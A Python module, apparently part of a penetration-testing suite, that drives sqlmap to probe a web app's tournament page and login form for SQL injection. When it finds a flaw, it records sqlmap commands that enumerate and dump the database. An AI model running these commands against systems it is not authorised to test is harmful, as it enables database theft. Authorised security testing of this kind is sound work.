"""M18 — sqlmap."""

import os
import shutil

from lib import common

META = {"id": "M18"}


def run(ctx):
    out, f = [], []
    if not shutil.which("sqlmap"):
        return common.resultado("sqlmap ausente", [common.achado(
            "info", "sqlmap não instalado", "apt install sqlmap", "",
            explorar=[], corrigir="")])

    cookie, tok, _ = common.csrf("/login/", ctx)
    base = ["sqlmap", "--batch", "--level", "4", "--risk", "2",
            "--timeout", "12", "--retries", "1",
            "--output-dir", os.path.join(ctx.logdir, "sqlmap")]

    testes = [
        ("GET /torneios/1/", base + ["-u", ctx.url("/torneios/1/*")]),
        ("POST /login/ nickname", base + [
            "-u", ctx.url("/login/"),
            "--data", f"csrfmiddlewaretoken={tok or ''}&nickname=admin&password=x",
            "--csrf-token", "csrfmiddlewaretoken",
            "--cookie", f"csrftoken={cookie or ''}",
            "-p", "nickname"]),
    ]

    for nome, cmd in testes:
        ctx.cmd(" ".join(cmd))
        _, o, _ = common.sh(cmd, timeout=420)
        o = str(o or "")
        out.append(f"--- {nome}\n{o[-4000:]}")
        if "is vulnerable" in o:
            linha = next(l for l in o.splitlines() if "vulnerable" in l)
            f.append(common.achado(
                "alto", f"Injecção SQL em {nome}", linha[:200],
                "Extracção directa da BD por HTTP, sem depender do 3306 exposto.",
                explorar=[" ".join(cmd) + " --dbs", " ".join(cmd) + " --dump"],
                corrigir=""))

    if not f:
        f.append(common.achado(
            "info", "Sem injecção SQL pelo HTTP",
            "path inteiro e POST nickname testados a --level 4 --risk 2",
            "A ORM parametriza; a via de dados é a porta 3306 (M19).",
            explorar=[], corrigir=""))
    return common.resultado("\n".join(out), f)